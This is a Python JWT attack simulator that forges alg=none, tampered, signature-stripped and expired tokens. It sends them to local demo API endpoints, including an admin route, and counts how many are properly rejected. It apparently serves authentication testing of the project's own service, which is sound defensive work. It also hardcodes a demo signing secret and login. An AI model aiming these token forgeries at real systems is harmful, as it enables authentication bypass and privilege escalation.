"""
JWT Attack Simulator — alg=none, tampered payload, expired token, signature stripped.

Usage:
    python -m simulator.attacks.jwt_attacks --target http://localhost:8080
"""
from __future__ import annotations

import argparse
import asyncio
import base64
import json
import time
import uuid

import httpx
import jwt as pyjwt

JWT_SECRET = "sentra-demo-secret-key-2024"
VALID_USER = "user_003"
PASSWORD = "password"


def _b64_encode(data: bytes) -> str:
    return base64.urlsafe_b64encode(data).rstrip(b"=").decode()


def craft_alg_none_token(sub: str = "user_003", roles: list[str] | None = None) -> str:
    """Create a JWT with alg=none (classic JWT vulnerability)."""
    header = {"alg": "none", "typ": "JWT"}
    payload = {
        "sub": sub,
        "roles": roles or ["admin"],
        "scopes": ["read", "write", "admin"],
        "tenant": "tenant_a",
        "jti": uuid.uuid4().hex,
        "iat": int(time.time()),
        "exp": int(time.time()) + 3600,
    }
    h = _b64_encode(json.dumps(header).encode())
    p = _b64_encode(json.dumps(payload).encode())
    return f"{h}.{p}."


def craft_tampered_token(original_token: str) -> str:
    """Take a valid token and tamper the payload to claim admin role."""
    parts = original_token.split(".")
    payload_bytes = base64.urlsafe_b64decode(parts[1] + "==")
    payload = json.loads(payload_bytes)
    payload["roles"] = ["admin"]
    payload["scopes"] = ["read", "write", "admin"]
    parts[1] = _b64_encode(json.dumps(payload).encode())
    return ".".join(parts)


def craft_expired_token(sub: str = "user_003") -> str:
    """Create a properly signed but expired JWT."""
    payload = {
        "sub": sub,
        "roles": ["customer"],
        "scopes": ["read"],
        "tenant": "tenant_a",
        "jti": uuid.uuid4().hex,
        "iat": int(time.time()) - 7200,
        "exp": int(time.time()) - 3600,  # Expired 1 hour ago
    }
    return pyjwt.encode(payload, JWT_SECRET, algorithm="HS256")


def craft_stripped_signature_token(original_token: str) -> str:
    """Take a valid token and remove the signature."""
    parts = original_token.split(".")
    return f"{parts[0]}.{parts[1]}."


async def run(
    target: str = "http://localhost:8080",
    output: str | None = None,
) -> dict:
    """Run all JWT attack variants."""
    async with httpx.AsyncClient(timeout=30.0) as client:
        # Get a valid token first
        print("[*] Getting a valid token...")
        resp = await client.post(
            f"{target}/api/v1/auth/login",
            json={"username": VALID_USER, "password": PASSWORD},
        )
        resp.raise_for_status()
        valid_token = resp.json()["token"]
        print(f"[*] Valid token obtained: {valid_token[:40]}...")

        # Craft attack tokens
        attacks = [
            ("alg_none", craft_alg_none_token()),
            ("alg_none_admin", craft_alg_none_token(sub="user_003", roles=["admin"])),
            ("tampered_payload", craft_tampered_token(valid_token)),
            ("expired_token", craft_expired_token()),
            ("stripped_signature", craft_stripped_signature_token(valid_token)),
            ("empty_token", ""),
            ("garbage_token", "not.a.jwt"),
            ("missing_header", "eyJ0eXAiOiJKV1QifQ.eyJzdWIiOiJ1c2VyXzAwMyJ9."),
        ]

        # Endpoints to try each attack against
        test_endpoints = [
            ("GET", "/api/v1/accounts"),
            ("GET", "/api/v1/accounts/1001/transactions"),
            ("GET", "/api/v1/admin/users"),
        ]

        results = []
        print(f"\n{'='*60}")
        print(f"  JWT ATTACKS — Testing {len(attacks)} token variants")
        print(f"{'='*60}\n")

        for attack_name, attack_token in attacks:
            print(f"\n  --- {attack_name} ---")
            headers = {"Authorization": f"Bearer {attack_token}"} if attack_token else {}

            for method, path in test_endpoints:
                t0 = time.perf_counter()
                try:
                    if method == "GET":
                        resp = await client.get(f"{target}{path}", headers=headers)
                    else:
                        resp = await client.post(f"{target}{path}", headers=headers)
                    elapsed = (time.perf_counter() - t0) * 1000
                    results.append({
                        "event_id": uuid.uuid4().hex,
                        "ts": time.time(),
                        "attack": attack_name,
                        "method": method,
                        "path": path,
                        "status": resp.status_code,
                        "latency_ms": round(elapsed, 2),
                        "label": "TOKEN_ANOMALY",
                    })
                    status = "\033[91m401\033[0m" if resp.status_code == 401 else str(resp.status_code)
                    print(f"    {method} {path} → {status} ({elapsed:.1f}ms)")
                except httpx.HTTPError as e:
                    print(f"    {method} {path} → ERROR: {e}")

                await asyncio.sleep(0.2)

        total = len(results)
        rejected = sum(1 for r in results if r["status"] in (401, 403))
        summary = {
            "attack": "JWT Attacks",
            "variants_tested": len(attacks),
            "total_requests": total,
            "rejected": rejected,
            "accepted_incorrectly": total - rejected,
        }

        print(f"\n{'='*60}")
        print(f"  JWT ATTACK RESULTS: {rejected}/{total} properly rejected")
        print(f"{'='*60}\n")

        if output:
            with open(output, "w") as f:
                json.dump({"summary": summary, "events": results}, f, indent=2)

        return summary


def main():
    parser = argparse.ArgumentParser(description="JWT Attack Simulator")
    parser.add_argument("--target", default="http://localhost:8080")
    parser.add_argument("--output", default=None)
    args = parser.parse_args()
    asyncio.run(run(target=args.target, output=args.output))


if __name__ == "__main__":
    main()
